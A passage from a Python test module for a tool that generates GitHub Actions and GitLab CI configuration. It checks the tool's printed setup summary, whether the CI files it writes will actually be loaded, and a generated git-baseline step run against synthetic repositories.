# invisible. A shrunken axis reports fewer tests and stays green.
_SUMMARY_CI_VALUES = ["github", "gitlab", "both"]


@pytest.mark.parametrize("lang", sorted(_SUMMARY_MARKERS))
# ⛔ The SHARED constant, not a third hand-copied list. This axis used to
# spell `["github", "gitlab", "both"]` inline, so
# `test_summary_axes_cannot_shrink_silently` pinned the sibling axis while
# this one could quietly lose
# a value — and `github` is the leg with no `include:` indirection to rescue
# it, i.e. the one that needs the subdirectory warning most.
@pytest.mark.parametrize("ci", _SUMMARY_CI_VALUES)
def test_output_dir_below_the_repo_root_is_never_an_all_clear(
    lang, ci, tmp_path, capsys, monkeypatch,
) -> None:
    """⛔ The subdirectory leg was added to stop a false all-clear, and the
    all-clear itself was never pinned.

    `_enclosing_repo_root` was tested only as a pure function: no test drove
    `_print_summary` with an output dir inside a work-tree, so deleting the
    whole ⚠️ step, and dropping the subdirectory case from the "still has
    work" condition, both survived the suite. The second one restores
    "Commit and push — CI will automatically validate your config" for a run
    whose pipeline the repository root does not include — #1357 re-created
    and certified, which is the exact sentence this leg exists to prevent.

    GitHub needs it more than GitLab, not less: GitLab can be rescued from
    the root with `include:`, GitHub Actions has no such indirection.
    """
    monkeypatch.setattr(_init_lang, "CLI_LANG", lang)
    repo = tmp_path / "repo"
    (repo / ".git").mkdir(parents=True)
    sub = repo / "alerting"
    sub.mkdir()

    config = {
        "ci": ci, "deploy": "kustomize", "rule_packs": ["mariadb"],
        "tenants": ["db-a"], "namespace": "monitoring",
        "da_tools_image": "ghcr.io/vencil/da-tools:latest",
    }
    created = _init_generate.run_init(config, str(sub))
    _init_summary._print_summary(created, str(sub), config)
    summary = capsys.readouterr().out

    assert "⚠️" in summary, (
        f"a run into `alerting/` reported no warning at all.\n{summary}")
    assert "alerting" in summary, (
        f"the warning never names the subdirectory.\n{summary}")
    # ⛔ The load-bearing half: no unconditional promise anywhere.
    assert not [
        ln for ln in summary.splitlines()
        if ("automatically validate" in ln or "會自動驗證" in ln)
        and "only" not in ln.lower() and "才會" not in ln
    ], (f"the summary promised unconditional validation for CI config "
        f"written below the repository root.\n{summary}")


def test_summary_axes_cannot_shrink_silently() -> None:
    assert set(_ROOT_SHAPES) == {
        "greenfield", "wired", "needs-append", "needs-include",
        "needs-convert", "unparseable-with-include", "unparseable-no-include",
    }, sorted(_ROOT_SHAPES)
    assert _SUMMARY_CI_VALUES == ["github", "gitlab", "both"]


@pytest.mark.parametrize("lang", sorted(_SUMMARY_MARKERS))
@pytest.mark.parametrize("ci", _SUMMARY_CI_VALUES)
@pytest.mark.parametrize("shape", sorted(_ROOT_SHAPES))
def test_summary_wiring_line_reports_what_init_actually_did(
    lang, shape, ci, tmp_path, capsys, monkeypatch,
) -> None:
    monkeypatch.setattr(_init_lang, "CLI_LANG", lang)
    wired_phrase, paste_phrase = _SUMMARY_MARKERS[lang]

    root = tmp_path / f"{shape}-{ci}"
    root.mkdir()
    body = _ROOT_SHAPES[shape]
    if body is not None:
        (root / ".gitlab-ci.yml").write_text(
            body, encoding="utf-8", newline="\n")

    config = {
        "ci": ci,
        "deploy": "kustomize",
        "rule_packs": ["mariadb"],
        "tenants": ["db-a"],
        "namespace": "monitoring",
        "da_tools_image": "ghcr.io/vencil/da-tools:latest",
    }
    created = _init_generate.run_init(config, str(root))
    _init_summary._print_summary(created, str(root), config)
    summary = capsys.readouterr().out
    # Markers are matched case-insensitively: the English strings capitalise
    # at the start of a step ("Paste the include above"), and pinning case
    # would make this test fail on rewording rather than on regression.
    haystack = summary.lower()
    # ⛔ The needs-work marker is the bare ⚠️ glyph, which grades "is any step
    # flagged" over the WHOLE summary. That was sound while CI wiring was the
    # only thing that could warn. It no longer is: the apply stage now warns
    # that cluster credentials are the customer's step, and that warning is
    # true on every path including `--ci github` and greenfield — so an
    # unscoped ⚠️ made six of these rows fail for a warning they are not
    # about. Scope it to lines that name a CI artifact, which is what every
    # wiring warning does and what no other step does.
    _CI_PATH_HINTS = (".gitlab-ci.yml", ".gitlab-ci.d/", ".github/workflows/")
    wiring = "\n".join(
        ln for ln in summary.splitlines()
        if any(hint in ln for hint in _CI_PATH_HINTS)
    ).lower()

    if ci == "github":
        # ⛔ The `--ci github` summary had no assertion of any kind, which is
        # how "delete the GitHub wiring line" survived. Two properties: the
        # wiring line is present and names the workflow, and nothing GitLab
        # is mentioned at all — the root shell is not written on this path,
        # so any GitLab sentence here would be describing a file that does
        # not exist.
        assert any(
            "GitHub Actions" in ln and _GH_WORKFLOW.as_posix() in ln
            for ln in summary.splitlines()
        ), f"--ci github printed no GitHub wiring line.\n{summary}"
        assert _GL_ROOT_SHELL.as_posix() not in summary, (
            "--ci github mentioned the GitLab root shell, which this path "
            f"never writes.\n{summary}"
        )
        assert paste_phrase not in wiring, (
            f"--ci github asked for GitLab wiring.\n{summary}")
        return

    if ci == "gitlab":
        # ⛔ The MIRROR of the `github` arm above, and its absence was a
        # finding: that arm carried the symmetric argument in prose ("any
        # GitLab sentence here would be describing a file that does not
        # exist") while only one direction was asserted. Measured — widening
        # the GitHub wiring line's guard to `if True:` left the whole of
        # tests/ops green while `--ci gitlab` printed "GitHub wiring done:
        # .github/workflows/dynamic-alerting.yaml sits where GitHub Actions
        # auto-loads it" for a file the run never wrote. #1357's own shape, on
        # the leg this test declares it is watching.
        assert _GH_WORKFLOW.as_posix() not in summary, (
            "--ci gitlab mentioned the GitHub workflow, which this path "
            f"never writes.\n{summary}"
        )
        assert "GitHub Actions" not in summary, (
            "--ci gitlab named GitHub Actions in its summary.\n"
            f"{summary}"
        )

    if shape == "greenfield":
        # We wrote the root shell ourselves this run. Saying "already in
        # place — nothing to do" about our own new file is a false report of
        # a customer-owned pipeline, and it suppresses nothing the customer
        # needs, so no other assertion would catch it.
        assert wired_phrase not in haystack, (
            "a greenfield run described the root shell it just wrote as the "
            f"customer's pre-existing one.\nsummary was:\n{summary}"
        )
        assert paste_phrase not in wiring, (
            "a greenfield run asked the customer to paste an include the "
            f"tool already wrote.\nsummary was:\n{summary}"
        )
    elif shape == "wired":
        assert wired_phrase in haystack, (
            "an already-wired root file did not get the nothing-to-do "
            f"sentence.\nsummary was:\n{summary}"
        )
        assert paste_phrase not in wiring, (
            "the summary told a customer whose root file already includes "
            f"our pipeline to paste it again.\nsummary was:\n{summary}"
        )
    else:
        # Every remaining shape leaves the customer with work to do.
        assert paste_phrase in wiring, (
            f"shape {shape!r} did not flag that manual wiring is required."
            f"\n{summary}"
        )
        assert f"- local: {_GL_PIPELINE.as_posix()}" in summary, summary
        if shape == "needs-include":
            # No `include:` key at all — a brand-new top-level key appended
            # at the end of the document is style-independent, so the
            # ready-made block is safe here and only here.
            assert any(ln.strip() == "include:"
                       for ln in summary.splitlines()), summary
        else:
            # ⛔ Every other existing-file shape gets the END STATE, never a
            # paste-ready fragment. A fragment carries indentation and
            # block/flow style we cannot see: scalar / single-mapping /
            # empty `include:`, flow sequences, aliases, and block lists
            # indented 0 or 4 spaces were each demonstrated to turn the
            # customer's whole root pipeline into a syntax error when they
            # followed the printed instruction.
            assert "<keep your existing entries here>" in summary, (
                f"shape {shape!r} was handed a paste-ready fragment instead "
                f"of the end-state example.\nsummary was:\n{summary}"
            )
            # ⛔ WHICH lead sentence. Up to here every needs-work shape got
            # byte-identical assertions, so `unparseable-with-include` — the
            # row added for exactly one behaviour — graded nothing that
            # `needs-append` did not already grade. It was decorative.
            #
            # The behaviour it exists for: a document that did not parse is
            # still LINE-SCANNED for a top-level `include:`, because
            # `!reference` is the ordinary route into "did not parse" and a
            # pipeline sophisticated enough to use it almost certainly
            # already has one — the exact repo where a second `include:` key
            # silently deletes the customer's own entries. So the classifier
            # answers NEEDS_APPEND there, not UNPARSEABLE, and the printed
            # lead says "already has an `include:`" rather than "could not be
            # parsed". Both mutations that erase the scan (return
            # UNPARSEABLE unconditionally; make `_GL_INCLUDE_KEY_RE` never
            # match) survived until this assertion existed.
            unparseable_lead = {
                "en": "could not be parsed",
                "zh": "無法解析它",
            }[lang]
            has_include_lead = {
                "en": "already has an `include:`",
                "zh": "且已經有 `include:`",
            }[lang]
            if shape == "unparseable-no-include":
                assert unparseable_lead in summary, (
                    "a root file that neither parses nor carries an "
                    f"`include:` was not reported as unparseable.\n{summary}")
            else:
                assert has_include_lead in summary, (
                    f"shape {shape!r} was told its root file could not be "
                    "parsed, when what we can see is that it HAS an "
                    "`include:`. For the `!reference` case that is the "
                    "difference between 'edit your existing include' and a "
                    "sentence that invites a second `include:` key — which "
                    f"drops every entry they have.\n{summary}")
                assert unparseable_lead not in summary, (
                    f"shape {shape!r} got the unparseable lead as well.\n"
                    f"{summary}")

    if ci == "both":
        # ⛔ Deleting the GitHub wiring line, and deleting the `--ci both`
        # carve-out that stops a GitLab-only manual step from being spoken
        # over "GitHub Actions + GitLab CI", both survived the whole suite.
        # The carve-out carries an eight-line comment arguing it is
        # load-bearing; nothing pinned it.
        # ⛔ The SENTENCE, not the platform name. Every `--ci both` summary
        # contains "GitHub Actions" twice — the wiring line and the closing
        # line — so a bare substring test is satisfied by the closing line
        # and deleting the wiring line entirely survives. Match it by the
        # workflow path it must name.
        assert any(
            "GitHub Actions" in ln and _GH_WORKFLOW.as_posix() in ln
            for ln in summary.splitlines()
        ), (f"--ci both printed no GitHub wiring line naming "
            f"{_GH_WORKFLOW.as_posix()}.\n{summary}")
        if shape not in ("greenfield", "wired"):
            # The defect this pins is the COMBINED platform name being used
            # for a GitLab-only condition — "only then does GitHub Actions +
            # GitLab CI validate", two steps after a line saying GitHub
            # wiring is already done. Naming the two legs separately in one
            # sentence is the fix, so grep for the combined name, not for a
            # gating word.
            assert "GitHub Actions + GitLab CI" not in summary, (
                "a GitLab-only manual step was spoken over the combined "
                "platform name — GitHub auto-loads .github/workflows/ and "
                f"validates on push regardless.\n{summary}"
            )

    # ⛔ In every shape and locale: the closing line must not resurrect the
    # unconditional pre-#1357 claim. Stated as a property rather than a
    # sentence so it cannot be satisfied by rewording.
    needs_action = shape == "needs-append"
    closing = [ln for ln in summary.splitlines() if "GitLab CI" in ln]
    assert closing, f"no closing platform line at all.\n{summary}"
    if needs_action:
        # ⛔ The property is "does not promise unconditional validation", not
        # "contains the word include". The remedy is not always an include —
        # on the `--output-dir`-below-repo-root path it is "move the file",
        # and GitHub has no include mechanism at all — so pinning the word
        # made the assertion fail on a correct rewording rather than on a
        # regression. What must never come back is the bare promise.
        unconditional = [
            ln for ln in closing
            if ("automatically validate" in ln or "會自動驗證" in ln)
            and "only" not in ln.lower() and "才會" not in ln
        ]
        assert not unconditional, (
            "the closing line promises validation unconditionally on a path "
            f"where the customer still has work to do.\n{summary}"
        )


# ============================================================
# ── The #1357 property, stated platform-generally ──
# ============================================================

# Where each platform LOOKS, as a predicate on a repo-relative POSIX path.
# ⛔ Enumerated from the platforms' own loading rules, not from what this
# generator happens to emit — the whole point is to catch an artifact written
# somewhere new.
_AUTOLOADED = {
    "github": lambda p: bool(
        re.fullmatch(r"\.github/workflows/[^/]+\.ya?ml", p)
    ),
    "gitlab": lambda p: p == ".gitlab-ci.yml",
}

# Which generated paths belong to which platform (a path can only be judged
# against the platform that would load it).
_PLATFORM_OF = {
    "github": lambda p: p.startswith(".github/"),
    "gitlab": lambda p: p == ".gitlab-ci.yml" or p.startswith(".gitlab-ci.d/"),
}


def _unreachable_ci_artifacts(files: dict[str, str]) -> list[str]:
    """Return the CI artifacts that neither run nor explain how to make them.

    ``files`` maps repo-relative POSIX path -> file text. An artifact passes if
    EITHER of the two things #1357 asks for is true:

      1. it sits at a location its platform auto-loads; or
      2. it is wired in from such a location — some auto-loaded artifact of the
         same platform names it — or it carries the wiring instructions itself
         (its own text names the auto-loaded path AND the mechanism).

    Branch 2's second half is what keeps the property honest for a tool that
    may legitimately be unable to write the auto-loaded file (a customer repo
    that already has one): "here is the line to paste" is a real answer, and a
    file that says nothing is not.
    """
    unreachable = []
    for path, text in sorted(files.items()):
        platform = next(
            (name for name, owns in _PLATFORM_OF.items() if owns(path)), None,
        )
        if platform is None:
            continue
        if _AUTOLOADED[platform](path):
            continue
        wired_from = any(
            path in other_text
            for other, other_text in files.items()
            if _PLATFORM_OF[platform](other) and _AUTOLOADED[platform](other)
        )
        self_documents = "include" in text and any(
            _AUTOLOADED[platform](cand)
            for cand in re.findall(r"[\w./-]+\.ya?ml", text)
        )
        if not (wired_from or self_documents):
            unreachable.append(path)
    return unreachable


def test_unreachable_ci_artifact_detector_can_say_no() -> None:
    """⛔ The control. Without it the property test below proves nothing.

    Every input this classifier meets in practice passes, so a version of it
    that returns ``[]`` unconditionally would be indistinguishable from a
    correct one. These three cases are the shapes #1357 actually described,
    each hand-built to be rejected for a different reason.
    """
    # The pre-#1357 world: a pipeline nothing loads and nothing explains.
    assert _unreachable_ci_artifacts({
        ".gitlab-ci.d/dynamic-alerting.yml": "stages: [validate]\n",
    }) == [".gitlab-ci.d/dynamic-alerting.yml"]

    # A root file that exists but includes something else entirely.
    assert _unreachable_ci_artifacts({
        ".gitlab-ci.yml": "include:\n  - local: .gitlab-ci.d/other.yml\n",
        ".gitlab-ci.d/dynamic-alerting.yml": "stages: [validate]\n",
    }) == [".gitlab-ci.d/dynamic-alerting.yml"]

    # A GitHub workflow parked outside the auto-loaded directory.
    assert _unreachable_ci_artifacts({
        ".github/dynamic-alerting.yaml": "name: x\n",
    }) == [".github/dynamic-alerting.yaml"]

    # ⛔ `self_documents` is a conjunction, and only its first half is
    # exercised above. Weakening it to `"include" in text` leaves every other
    # case here green, which would let a pipeline that merely *uses* `include:`
    # for its own composition certify itself as reachable — #1357 regressing
    # to green. This case pins the second half: the word is present, the
    # filenames it names are real, and not one of them is auto-loaded.
    assert _unreachable_ci_artifacts({
        ".gitlab-ci.d/dynamic-alerting.yml": (
            "include:\n"
            "  - local: .gitlab-ci.d/shared-jobs.yml\n"
            "stages: [validate]\n"
        ),
    }) == [".gitlab-ci.d/dynamic-alerting.yml"]

    # …and the two passing shapes, so the classifier is not simply strict.
    assert _unreachable_ci_artifacts({
        ".gitlab-ci.yml": "include:\n  - local: .gitlab-ci.d/dynamic-alerting.yml\n",
        ".gitlab-ci.d/dynamic-alerting.yml": "stages: [validate]\n",
    }) == []
    assert _unreachable_ci_artifacts({
        ".github/workflows/dynamic-alerting.yaml": "name: x\n",
    }) == []


@pytest.mark.parametrize("ci,deploy", MATRIX)
def test_generated_ci_config_is_reachable_or_ships_wiring(
    generated, ci, deploy,
) -> None:
    """#1357's assertion, in the issue's own words, for every platform.

    「產出的 CI 設定必須位於該平台會自動載入的位置，或產物本身帶有接線說明」
    — generated CI config must sit where its platform auto-loads it, or ship
    the wiring instructions with it.

    ⛔ Deliberately NOT "assert the root .gitlab-ci.yml exists": that is the
    current implementation of the property, and pinning an implementation is
    what let the original defect stand for so long — every existing check
    validated the file that was written, none asked whether anything would
    read it. Stated as a property, a future move of the pipeline (to
    `.gitlab/ci/`, into the root file directly, wherever) is only red if it
    breaks reachability. `test_unreachable_ci_artifact_detector_can_say_no` is
    the control that keeps this from being a tautology.

    ⛔ **SCOPE — this holds for GREENFIELD only, and that is measured, not
    assumed.** The `generated` fixture initialises into an empty directory, so
    `da-tools init` writes the root `.gitlab-ci.yml` itself. On a BROWNFIELD
    repo (customer already has a root pipeline) the tool deliberately does not
    touch it, and this same classifier reports the artifact as UNREACHABLE:

        greenfield  -> []
        brownfield  -> ['.gitlab-ci.d/dynamic-alerting.yml']

    That is not a hole in the product — the remedy is real, it is just printed
    to stdout (the paste-ready `include:` block), which a file-tree classifier
    cannot see. The brownfield half is pinned by
    `test_gitlab_root_shell_wires_the_pipeline` phase 2 (existing root file
    left byte-identical) and by the summary assertions in
    `test_init_project.py`.

    ⚠️ Stated explicitly because the property above reads as universal and is
    not. The ninth blind review found the docstring claiming the general
    property while the axis that would falsify it was never instantiated —
    the recurring shape of "宣稱窮舉卻少一維的軸". Widening the fixture to
    brownfield is a bigger change (the whole matrix doubles); disclosing the
    boundary is the honest interim.
    """
    root = generated[(ci, deploy)]
    files = {
        p.relative_to(root).as_posix(): p.read_text(encoding="utf-8")
        for p in root.rglob("*") if p.is_file()
    }
    ci_files = {
        p for p in files
        if any(owns(p) for owns in _PLATFORM_OF.values())
    }
    assert ci_files, (
        f"--ci {ci} --deploy {deploy} wrote no CI artifact at all "
        f"(files: {sorted(files)}) — this test would have verified nothing."
    )

    unreachable = _unreachable_ci_artifacts(files)
    assert not unreachable, (
        f"`da-tools init --ci {ci} --deploy {deploy}` wrote CI config at "
        f"{unreachable}, which the target platform does not auto-load and "
        "which nothing wires in or explains. That is #1357: a file that "
        "validates perfectly and never runs. Either put it where the platform "
        "looks, include it from there, or ship the wiring instructions inside "
        "it."
    )


_BASELINE_STEP = "Resolve base config snapshot"
_SHELL_TOOLS = ("git", "bash", "tar")


def _extract_step(root: Path, step_name: str) -> tuple[dict, dict, dict]:
    """Return (the named step, the workflow-level env, the job-level env)."""
    wf = load_workflow(root / _GH_WORKFLOW)
    job = wf["jobs"]["generate"]
    steps = job["steps"]
    for step in steps:
        if step.get("name") == step_name:
            return (
                step,
                {k: str(v) for k, v in (wf.get("env") or {}).items()},
                {k: str(v) for k, v in (job.get("env") or {}).items()},
            )
    raise AssertionError(
        f"{step_name!r} is not in the generate job; steps are "
        f"{[s.get('name') for s in steps]}"
    )


# The Actions expressions this harness knows how to stand in for. Anything
# else must fail loudly rather than be dropped — see _resolve_step_env.
_EXPRESSION_STANDINS = {"${{ github.event.pull_request.base.sha }}": "base_sha"}


def _resolve_step_env(step: dict, wf_env: dict, job_env: dict, *,
                      base_sha: str, expect_step_env: bool = True) -> dict:
    """Build the step's environment FROM the step, not from this file.

    ⛔ This reads `step["env"]` on purpose. An earlier version of this harness
    exported `BASE_SHA` itself, which made the generated `env:` block invisible
    to every test here: deleting that block left the whole module green while
    the shipped step lost its only binding to the PR's base commit — and the
    step then failed with "the checkout step needs fetch-depth: 0" on a
    repository whose checkout was already correct, i.e. two unrelated causes
    collapsing into one message. Supplying the value here instead of reading it
    would re-open exactly that hole.
    """
    known = {"base_sha": base_sha}
    # ⛔ ALL THREE Actions env scopes, in the order the runner applies them:
    # workflow, then job, then step. An earlier version read workflow and
    # step and silently dropped the job level — measured: giving the
    # `generate` job its own `CONFIG_DIR` left every test in this file green
    # while the shipped step would have run against a different directory,
    # taken the "no config here" branch and reported a first import. Reading
    # two of three scopes is the same shape of hole this function exists to
    # close, one level up.
    resolved = {}
    for key, raw in {**wf_env, **job_env}.items():
        value = str(raw).strip()
        assert "${{" not in value, (
            f"workflow env {key}={value!r} is an Actions expression this "
            "harness has no stand-in for. Add one to _EXPRESSION_STANDINS and "
            "resolve it here — exporting it verbatim would put a literal "
            "'${{ ... }}' into the shell and hide whatever it binds."
        )
        resolved[key] = value
    step_env = step.get("env") or {}
    if expect_step_env:
        assert step_env, (
            f"step {step.get('name')!r} declares no `env:`. If the generated "
            "step stopped binding the base commit that way, this harness would "
            "quietly supply nothing and the resulting failure would read as a "
            "shallow clone. Update this harness deliberately, do not delete "
            "the assertion."
        )
    else:
        # Pinning the ABSENCE, the same way `_cli_gh_triggers` pins the missing
        # `branches:` key. The blast-radius step draws CONFIG_DIR and
        # DA_TOOLS_IMAGE from the workflow scope and binds nothing itself;
        # saying so here means a step that STARTS binding something cannot slip
        # past this harness under a flag that was meant to say "nothing to
        # bind".
        assert not step_env, (
            f"step {step.get('name')!r} now declares `env:` "
            f"({sorted(step_env)}), but this call site says it binds nothing. "
            "Resolve the new binding here instead of flipping the flag."
        )
    for key, raw in step_env.items():
        value = str(raw).strip()
        if "${{" in value:
            slot = _EXPRESSION_STANDINS.get(value)
            assert slot is not None, (
                f"step env {key}={value!r} is an Actions expression this "
                "harness has no stand-in for. Add one to _EXPRESSION_STANDINS "
                "— dropping it makes the binding invisible again."
            )
            value = known[slot]
        resolved[key] = value
    return resolved


_RUN_EXPRESSION = re.compile(r"\$\{\{\s*([^}]+?)\s*\}\}")


def _substitute_run_expressions(body: str, *, workspace: str,
                                env: dict) -> str:
    """Stand in for the runner's expression pass over a ``run:`` body.

    ⛔ Without this the script reaches bash with a literal ``${{ ... }}`` in
    it, which is a bad substitution rather than the path the runner would have
    produced. That is not a hypothetical: an earlier counterfactual for this
    module fed a raw ``${{ github.event.pull_request.base.sha }}`` to bash and
    reported every case as loudly failing, when substituting it correctly
    showed every case passing SILENTLY — the opposite conclusion, from the
    same experiment.

    Unknown expressions are a hard failure for the same reason
    ``_resolve_step_env`` refuses them: standing in for one incorrectly is
    worse than not running the step at all.
    """
    def repl(match: "re.Match[str]") -> str:
        expr = match.group(1)
        if expr == "github.workspace":
            # `.` rather than an absolute path: this bash may be WSL, which
            # mangles a Windows drive path. Every other path in these steps is
            # already relative to the working directory.
            return workspace
        if expr.startswith("env."):
            key = expr[len("env."):]
            assert key in env, (
                f"`run:` references ${{{{ env.{key} }}}}, which is not in the "
                f"resolved environment ({sorted(env)}). The runner would "
                "expand it to an empty string and the step would act on a "
                "path that is missing its middle segment."
            )
            return env[key]
        raise AssertionError(
            f"`run:` contains ${{{{ {expr} }}}}, an Actions expression this "
            "harness has no stand-in for. Add one here — leaving it verbatim "
            "puts a bad substitution into the shell and the resulting failure "
            "says nothing about the step."
        )
    return _RUN_EXPRESSION.sub(repl, body)


def _git(repo: Path, *args: str) -> str:
    # `-c` overrides rather than inheriting: a developer with a global
    # commit.gpgsign or core.hooksPath would otherwise make these fixture
    # commits FAIL (not skip), turning a local git preference into a red test.
    p = subprocess.run(
        ["git", "-c", "commit.gpgsign=false", "-c", "core.hooksPath=", *args],
        cwd=repo, capture_output=True, encoding="utf-8", errors="replace",
        timeout=60,
    )
    assert p.returncode == 0, f"git {' '.join(args)} failed: {p.stderr}"
    return p.stdout.strip()


# The two commits differ in this value so the extracted baseline can be
# checked for CONTENT, not just for a filename. Asserting the filename alone
# would pass just as happily if the step archived HEAD instead of the base —
# measured: swapping `git archive "$BASE_SHA"` for `git archive HEAD` left a
# filename-only oracle green.
_BASE_CPU = "70"
_HEAD_CPU = "90"


def _tenant_yaml(cpu: str, tenant: str = "db-a") -> str:
    return f'tenants:\n  {tenant}:\n    container_cpu: "{cpu}"\n'


def _symlinks_usable(tmp: Path) -> bool:
    """Can this host create a symlink at all? (Windows without privilege: no.)"""
    return can_symlink()   # _platform_fs's probe: tried once, cached


def _synthetic_repo(root: Path, *, base_has_config: bool,
                    export_ignore: str | None = None,
                    symlink: bool = False, submodule: bool = False) -> str:
    """Two commits; return the sha of the first, which plays the PR base.

    ``export_ignore`` is ``"all"`` (the whole config directory), ``"partial"``
    (one file of two) or ``None``. TWO tenant files, not one: with a single
    file, "expected count derived from ls-tree" and "expected count hardcoded
    to 1" are indistinguishable, so the derivation this step advertises had no
    behavioural coverage at all.
    """
    root.mkdir(parents=True, exist_ok=True)
    _git(root, "init", "-q", "-b", "main")
    _git(root, "config", "user.email", "test@example.invalid")
    _git(root, "config", "user.name", "test")
    (root / "README.md").write_text("base\n", encoding="utf-8", newline="\n")
    if export_ignore is not None:
        # `git archive` honours this; `git cat-file` does not. That asymmetry
        # is the whole reason the step needs a post-condition on what came
        # out, rather than only checks on what should have been there.
        rule = ("conf.d/ export-ignore\n" if export_ignore == "all"
                else "conf.d/db-b.yaml export-ignore\n")
        (root / ".gitattributes").write_text(rule, encoding="utf-8",
                                             newline="\n")
    if base_has_config and not submodule:
        (root / "conf.d").mkdir(exist_ok=True)
        (root / "conf.d" / "db-a.yaml").write_text(
            _tenant_yaml(_BASE_CPU), encoding="utf-8", newline="\n")
        # Its own tenant: a tenant declared in two files is a tree both
        # renderers refuse (config-diff, ADR-204), not a baseline.
        (root / "conf.d" / "db-b.yaml").write_text(
            _tenant_yaml(_BASE_CPU, "db-b"), encoding="utf-8", newline="\n")
        if symlink:
            # A reverse control. `git ls-tree` lists a symlink; `find -type f`
            # does not, so a count-based post-condition failed a perfectly
            # healthy repository here. Measured before the fix: rc=1 with the
            # extraction fully correct.
            symlink_or_skip("db-a.yaml", root / "conf.d" / "db-alias.yaml")
    _git(root, "add", "-A")
    if submodule:
        # A gitlink whose commit belongs to no repository reachable from here
        # — what a real submodule looks like from the superproject. Plumbing,
        # so the fixture needs no second repository. ⛔ AFTER `git add -A`:
        # that command stages deletions, and with no `conf.d` in the working
        # tree it removes the entry again. (Measured — the first version of
        # this fixture silently produced an ordinary "no config dir at base".)
        _git(root, "update-index", "--add", "--cacheinfo",
             f"160000,{'a' * 40},conf.d")
    _git(root, "commit", "-qm", "base")
    base_sha = _git(root, "rev-parse", "HEAD")

    if submodule:
        # Once `conf.d` is a gitlink in HEAD, `git add -A` will not descend
        # into it (its content belongs to the submodule, not here), so the
        # head commit has to change something else or there is nothing to
        # commit at all. Only the BASE matters for this state.
        (root / "README.md").write_text("head\n", encoding="utf-8",
                                        newline="\n")
    else:
        (root / "conf.d").mkdir(exist_ok=True)
        (root / "conf.d" / "db-a.yaml").write_text(
            _tenant_yaml(_HEAD_CPU), encoding="utf-8", newline="\n")
    _git(root, "add", "-A")
    _git(root, "commit", "-qm", "head")
    return base_sha


def _run_generated_step(step: dict, wf_env: dict, job_env: dict, work: Path,
                        base_sha: str, env_overrides: dict | None = None, *,
                        expect_step_env: bool = True,
                        stub_docker: tuple[int, str] | None = None,
                        stub_help: str = "  --at AT   Instant to read ... RFC3339\n"):
    (work / ".output").mkdir(parents=True, exist_ok=True)
    (work / "_runner_temp").mkdir(exist_ok=True)
    env = _resolve_step_env(step, wf_env, job_env, base_sha=base_sha,
                            expect_step_env=expect_step_env)
    # ⚠️ Only for values a CUSTOMER sets, never for a binding the artifact
    # declares. CONFIG_DIR is a documented knob; overriding it here simulates
    # someone who wrote it their own way, which is different in kind from the
    # harness inventing a value the workflow was supposed to supply.
    if env_overrides:
        for key in env_overrides:
            assert key in env, (
                f"{key} is not in the generated environment, so overriding it "
                "here would be this harness inventing a binding rather than "
                "varying a customer-set one."
            )
        env.update(env_overrides)
    # RUNNER_TEMP is supplied by the runner, not by the workflow, so it is the
    # one value this harness legitimately invents.
    env["RUNNER_TEMP"] = "_runner_temp"
    # Written into the script rather than passed through the child environment:
    # on a Windows host `bash` may be WSL, which starts a fresh Linux
    # environment and drops the parent's variables (measured — a passed
    # BASE_SHA arrived empty, and every case then failed identically for a
    # reason that had nothing to do with the step).
    prologue = "".join(f"export {k}='{v}'\n" for k, v in sorted(env.items()))
    if stub_docker is not None:
        rc, payload = stub_docker
        # A shell FUNCTION, not an executable on PATH: this bash may be WSL
        # running against a Windows filesystem, where the exec bit does not
        # stick and a PATH shim would silently never run — the step would then
        # reach the real `docker`, or none, and the case would pass or fail for
        # a reason unrelated to the guard under test. A function is resolved
        # ahead of PATH by the same shell that runs the step, so the
        # interception cannot fail quietly.
        #
        # The payload goes through a file so its content needs no quoting: the
        # EMPTY report is the whole point of three of these states, and an
        # inline `printf` would make "empty" a property of this harness's
        # escaping rather than of the stub.
        (work / "_stub_stdout").write_text(payload, encoding="utf-8",
                                           newline="\n")
        # `config-diff --help` is the step's probe for `--at` (an image up
        # to v2.9.0 rejects the flag); `stub_help` is what that image prints.
        (work / "_stub_help").write_text(stub_help, encoding="utf-8", newline="\n")
        prologue += (f"docker() {{ case \" $* \" in *\" --help \"*) cat _stub_help; return 0;; esac; "
                     f"printf '%s\\n' \"$@\" > _stub_args; "
                     f"cat _stub_stdout; return {rc}; }}\n")
    # The runner expands `${{ ... }}` before bash ever sees the body. Skipping
    # that leaves a bad substitution in the script, which fails for a reason
    # that has nothing to do with the step — see _substitute_run_expressions.
    body = _substitute_run_expressions(str(step["run"]), workspace=".",
                                       env=env)
    (work / "_step.sh").write_text(prologue + body,
                                   encoding="utf-8", newline="\n")
    # `bash -e` and a RELATIVE script name: that is the default shell Actions
    # uses for `run:` (note: no pipefail), and an absolute Windows path gets
    # mangled by this bash.
    return subprocess.run([_BASH, "-e", "_step.sh"], cwd=work,
                          capture_output=True, encoding="utf-8",
                          errors="replace", timeout=120)


@pytest.mark.skipif(
    any(shutil.which(t) is None for t in _SHELL_TOOLS),
    reason=f"executing the generated step needs {_SHELL_TOOLS} on PATH",
)
@pytest.mark.parametrize(
    "state,base_has_config,base_exists,export_ignore,symlink,want_rc,want_files", [
        ("normal", True, True, None, False, 0, ["db-a.yaml", "db-b.yaml"]),
        ("first_import", False, True, None, False, 0, []),
        ("base_not_in_clone", True, False, None, False, 1, []),
        # ⭐ These two are IMMUNITY proofs, not detection tests. `export-ignore`
        # is an archive-only attribute, and the step no longer extracts through
        # `git archive`, so a rule covering the whole directory or a single
        # file changes nothing about the baseline. Three earlier attempts to
        # DETECT the archive's silent omission were each falsified; removing
        # the cause is what finally held.
        ("export_ignored_all", True, True, "all", False, 0,
         ["db-a.yaml", "db-b.yaml"]),
        ("export_ignored_partial", True, True, "partial", False, 0,
         ["db-a.yaml", "db-b.yaml"]),
        # A gitlink at the config path: the entry exists, so a lookup of the
        # object it points at fails (that commit belongs to another repo) and
        # the fault used to be filed as a first import.
        ("config_dir_is_a_submodule", True, True, None, False, 1, []),
        # `git ls-tree -- conf.d/` lists the CHILDREN, so reading a type
        # out of it saw "blob" and rejected a healthy repository. The
        # step normalises the trailing slash; this pins that.
        ("config_dir_trailing_slash", True, True, None, False, 0,
         ["db-a.yaml", "db-b.yaml"]),
        # Reverse control: healthy input that a `-type f` count rejected.
        ("symlink_in_config_dir", True, True, None, True, 0,
         ["db-a.yaml", "db-alias.yaml", "db-b.yaml"]),
    ])
def test_generated_baseline_step_distinguishes_fault_from_first_import(
    generated, tmp_path, state, base_has_config, base_exists, export_ignore,
    symlink, want_rc, want_files,
) -> None:
    """Run the generated baseline step for real, across every state it must
    tell apart.

